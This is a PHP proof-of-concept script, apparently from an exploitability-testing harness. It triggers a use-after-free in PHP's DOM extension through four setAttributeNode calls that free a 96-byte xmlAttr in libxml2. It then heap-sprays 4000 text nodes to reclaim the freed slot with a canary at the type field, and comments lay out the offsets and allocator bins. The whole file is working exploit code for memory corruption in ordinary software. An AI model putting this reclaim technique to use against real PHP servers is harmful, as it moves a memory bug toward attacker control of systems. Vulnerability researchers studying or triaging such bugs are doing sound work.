<?php
// 22447 reclaim — DOM setAttributeNode xmlAttr UAF
//
// Root cause: 4 setAttributeNode calls create a scenario where xmlAddChild
// (element.c:742) frees a conflicting xmlAttr (96 bytes) inside libxml2.
// The PHP wrapper ($attribute2) still references the freed xmlAttr.
// During shutdown, dom_objects_free_storage reads node->type at offset 8.
//
// Call sequence:
//   Call 1: setAttributeNode($attribute1) → links attr1
//   Call 2: setAttributeNode($attribute4) → links attr4 (NS variant)
//   Call 3: setAttributeNode($attribute2) → unlinks attr1, links attr2
//   Call 4: setAttributeNode($attribute1) → unlinks attr4, xmlAddChild finds
//           attr2 as conflicting → xmlFreeProp(attr2) → 96 bytes freed
//
// Freed allocation: xmlAttr = 96 bytes → Zend MM bin #9 (96).
// access_offset=8, access_size=4 → xmlAttr.type field.
//
// Reclaim: createTextNode with 95-byte content → xmlStrndup allocates exactly
// 96 bytes. Content[8..11] = canary. All bytes non-null to prevent truncation.
// Content[40..47] non-null → xmlAttr.parent != NULL → no xmlFreeNode during
// shutdown (takes php_libxml_decrement_doc_ref path instead).

error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
if ($canary_hex === false || $canary_hex === '') exit(1);
$canary = hex2bin($canary_hex);
if ($canary === false || $canary === '') exit(1);

register_shutdown_function(function(){ exit(0); });

// === Reproduce UAF (all 4 calls from PoC) ===
$dom1 = Dom\HTMLDocument::createEmpty();
$attribute1 = $dom1->createAttribute("my-attribute");
$container = $dom1->appendChild($dom1->createElement("container"));
$attribute2 = $dom1->createAttribute("my-attribute");
$attribute4 = $dom1->createAttributeNS("urn:a", "my-attribute");
$container->setAttributeNode($attribute1);   // Call 1
$container->setAttributeNode($attribute4);   // Call 2
@$container->setAttributeNode($attribute2);  // Call 3: unlinks attr1, links attr2
@$container->setAttributeNode($attribute1);  // Call 4: FREE attr2 inside xmlAddChild

// === Spray to reclaim freed 96-byte slot ===
// createTextNode → xmlStrndup allocates strlen+1 = 96 bytes
// Content layout (overlays xmlAttr fields):
//   [0..7]   _private → non-null filler
//   [8..11]  type → RECLAIM_CANARY
//   [12..39] name/children/last → non-null filler
//   [40..47] parent → NON-NULL (prevents xmlFreeNode path)
//   [48..94] rest → non-null filler
$base = str_repeat("\x01", 95);
for ($j = 0; $j < strlen($canary) && (8 + $j) < 95; $j++) {
    $base[8 + $j] = $canary[$j];
}

$spray = [];
for ($i = 0; $i < 4000; $i++) {
    $spray[] = $dom1->createTextNode($base);
}

// Keep spray alive via circular reference leak
gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];
$GLOBALS['_ca'][] = $spray;

exit(0);
